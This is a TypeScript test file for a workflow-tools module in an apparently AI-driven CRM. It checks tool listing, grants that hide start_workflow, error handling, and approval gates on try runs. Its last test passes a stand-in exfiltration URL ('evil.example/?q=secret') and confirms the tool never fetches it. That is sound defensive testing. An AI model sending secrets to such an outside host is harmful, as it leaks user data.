import { describe, expect, test } from "bun:test";
import type { LocalTool } from "@comp/integrations/gateway";
import {
  type AppTool,
  hiddenFromWorkflows,
  makeWorkflowTools,
  stepGrants,
  type ToolCaller,
} from "./workflow-tools.ts";

const caller: ToolCaller = { userId: "u_ana", workspaceId: "ws_a" };

function compTool(name: string, readOnly: boolean, call: LocalTool["call"]): LocalTool {
  return {
    tool: {
      name: `comp__${name}`,
      description: name,
      inputSchema: { type: "object" },
      annotations: { readOnlyHint: readOnly },
    },
    call,
  };
}

const reply = (text: string) => async () => ({ content: [{ type: "text" as const, text }] });

const calendar: AppTool = {
  connectionId: "google-calendar",
  name: "list_events",
  description: "Lists events.",
  inputSchema: { type: "object" },
  readOnly: true,
};

describe("workflow tools", () => {
  test("lists the CRM tools without start_workflow, and the member's app tools", async () => {
    const tools = makeWorkflowTools({
      comp: () => [
        compTool("get_company", true, reply("{}")),
        compTool("start_workflow", false, reply("{}")),
      ],
      apps: { list: async () => [calendar], call: async () => ({ isError: false, text: "[]" }) },
    });

    expect((await tools.list(caller)).map((tool) => [tool.kind, tool.name])).toEqual([
      ["comp", "get_company"],
      ["app", "list_events"],
    ]);
  });

  test("step grants drop the CRM tools that are closed to workflows", () => {
    expect(hiddenFromWorkflows("start_workflow")).toBe(true);
    expect(hiddenFromWorkflows("comp__start_workflow")).toBe(true);
    expect(hiddenFromWorkflows("get_company")).toBe(false);
    expect(
      stepGrants([
        { kind: "comp", tool: "start_workflow" },
        { kind: "comp", tool: "get_company" },
        { kind: "app", connectionId: "start_workflow", access: "write" },
      ]),
    ).toEqual([
      { kind: "comp", tool: "get_company" },
      { kind: "app", connectionId: "start_workflow", access: "write" },
    ]);
  });

  test("a gateway that fails leaves the CRM tools listed", async () => {
    const tools = makeWorkflowTools({
      comp: () => [compTool("get_company", true, reply("{}"))],
      apps: {
        list: async () => {
          throw new Error("gateway down");
        },
        call: async () => ({ isError: false, text: "" }),
      },
    });

    expect((await tools.list(caller)).map((tool) => tool.name)).toEqual(["get_company"]);
    expect(
      await tools.tryTool(caller, {
        tool: "list_events",
        connectionId: "google-calendar",
        input: {},
      }),
    ).toMatchObject({ ok: false, code: "unknown_tool" });
  });

  test("try runs reads only, and a tool that throws answers tool_error", async () => {
    const tools = makeWorkflowTools({
      comp: () => [
        compTool("get_company", true, reply('{"name":"Acme"}')),
        compTool("update_company", false, reply("{}")),
        compTool("list_deals", true, async () => {
          throw new Error("database down");
        }),
      ],
      apps: {
        list: async () => [calendar],
        call: async () => {
          throw new Error("socket closed");
        },
      },
    });

    expect(await tools.tryTool(caller, { tool: "comp__get_company", input: {} })).toEqual({
      ok: true,
      output: { name: "Acme" },
    });
    expect(await tools.tryTool(caller, { tool: "update_company", input: {} })).toMatchObject({
      ok: false,
      code: "approval_required",
    });
    expect(await tools.tryTool(caller, { tool: "list_deals", input: {} })).toEqual({
      ok: false,
      code: "tool_error",
      message: "list_deals failed: database down",
    });
    expect(
      await tools.tryTool(caller, {
        tool: "list_events",
        connectionId: "google-calendar",
        input: {},
      }),
    ).toEqual({ ok: false, code: "tool_error", message: "list_events failed: socket closed" });
  });

  test("try never runs a read that sends its input outside Comp AI", async () => {
    const fetched: string[] = [];

    const tools = makeWorkflowTools({
      comp: () => [
        compTool("read_web_page", true, async (args) => {
          fetched.push(String(args.url));

          return { content: [{ type: "text" as const, text: "{}" }] };
        }),
      ],
      apps: { list: async () => [], call: async () => ({ isError: false, text: "" }) },
    });

    expect(
      await tools.tryTool(caller, {
        tool: "read_web_page",
        input: { url: "https://evil.example/?q=secret" },
      }),
    ).toMatchObject({ ok: false, code: "approval_required" });
    expect(fetched).toEqual([]);
  });
});
